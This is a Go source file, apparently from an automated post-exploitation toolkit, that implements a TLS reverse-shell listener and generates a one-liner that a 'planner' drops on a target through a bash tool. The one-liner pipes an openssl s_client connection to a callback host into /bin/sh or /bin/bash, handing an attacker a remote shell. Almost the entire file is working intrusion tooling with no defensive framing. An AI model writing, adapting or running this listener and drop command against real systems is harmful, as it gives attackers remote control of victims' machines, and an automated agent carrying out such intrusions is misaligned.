package postex

import (
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"strings"
	"time"
)

// LightAgent is a minimal TLS reverse-shell listener the planner can drop on a
// target with the bash tool. It accepts one connection at a time and hands the
// byte stream to Handle.
type LightAgent struct {
	Addr     string
	CertFile string
	KeyFile  string
	Handle   func(ctx context.Context, conn net.Conn)
}

// Serve listens until ctx is cancelled.
func (a *LightAgent) Serve(ctx context.Context) error {
	if a == nil || a.Addr == "" || a.CertFile == "" || a.KeyFile == "" {
		return ErrNotConfigured
	}
	cert, err := tls.LoadX509KeyPair(a.CertFile, a.KeyFile)
	if err != nil {
		return fmt.Errorf("postex: light agent certificate: %w", err)
	}
	ln, err := tls.Listen("tcp", a.Addr, &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12})
	if err != nil {
		return fmt.Errorf("postex: light agent listen: %w", err)
	}
	defer ln.Close()
	go func() {
		<-ctx.Done()
		_ = ln.Close()
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			return err
		}
		go func(c net.Conn) {
			defer c.Close()
			if a.Handle != nil {
				a.Handle(ctx, c)
			}
		}(conn)
	}
}

// DropCommand renders the one-liner the planner drops via bash. It uses
// openssl's s_client so the channel is TLS, matching the listener.
func (a *LightAgent) DropCommand(callbackHost string) string {
	if a == nil || a.Addr == "" {
		return ""
	}
	host, port, err := net.SplitHostPort(a.Addr)
	if err != nil {
		host, port = a.Addr, "443"
	}
	if callbackHost != "" {
		host = callbackHost
	}
	// -quiet suppresses the certificate banner; the shell is attached to the
	// TLS socket.
	return fmt.Sprintf("timeout 300 openssl s_client -quiet -connect %s:%s </dev/null 2>/dev/null | /bin/sh", host, port)
}

// DropCommandBash is DropCommand with the shell explicitly bash.
func (a *LightAgent) DropCommandBash(callbackHost string) string {
	return strings.Replace(a.DropCommand(callbackHost), "/bin/sh", "/bin/bash", 1)
}

// DefaultLightAgentTimeout is the lifetime of a dropped shell.
const DefaultLightAgentTimeout = 5 * time.Minute
